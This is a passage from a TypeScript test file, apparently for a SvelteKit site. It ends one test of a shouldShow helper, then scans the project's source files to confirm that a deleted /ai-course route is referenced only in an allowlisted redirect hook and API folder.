		expect(shouldShow(0, 0, true)).toBe(false);
		expect(shouldShow(3, 0, false)).toBe(false);
		expect(shouldShow(0, 2, false)).toBe(false);
		expect(shouldShow(5, 2, false)).toBe(false);
	});

	it('keeps the deleted /ai-course route out of all source (redirect + API only)', () => {
		const srcDir = path.resolve(__dirname, '../src');
		// Allowed to mention /ai-course:
		//  - hooks.server.ts: 301 redirect for legacy links
		//  - routes/api/ai-course/**: live D1-backed API endpoint (path prefix /api/ai-course)
		const allowlisted = ['hooks.server.ts', 'routes/api/ai-course'];

		const violations: string[] = [];

		function walk(dir: string) {
			for (const entry of fs.readdirSync(dir, { withFileTypes: true })) {
				const full = path.join(dir, entry.name);
				if (entry.isDirectory()) {
					walk(full);
					continue;
				}
				if (!/\.(svelte|ts)$/.test(entry.name)) continue;

				const rel = path.relative(srcDir, full).split(path.sep).join('/');
				if (allowlisted.some((a) => rel === a || rel.startsWith(a + '/'))) continue;

				const text = fs.readFileSync(full, 'utf-8');
				// /ai-course NOT preceded by a letter — so /api/ai-course is excluded.
				const re = /(^|[^a-zA-Z])\/ai-course(\/|['"`?\s#)]]|$)/g;
				let m: RegExpExecArray | null;
				while ((m = re.exec(text)) !== null) {
					const start = Math.max(0, m.index - 24);
					const snippet = text.slice(start, m.index + 32).replace(/\n/g, '\\n');
					violations.push(`${rel}: ...${snippet}...`);
				}
			}
		}

		walk(srcDir);

		expect(
			violations,
			`Deleted /ai-course route still referenced in source:\n${violations.join('\n')}`
		).toEqual([]);
	});
});
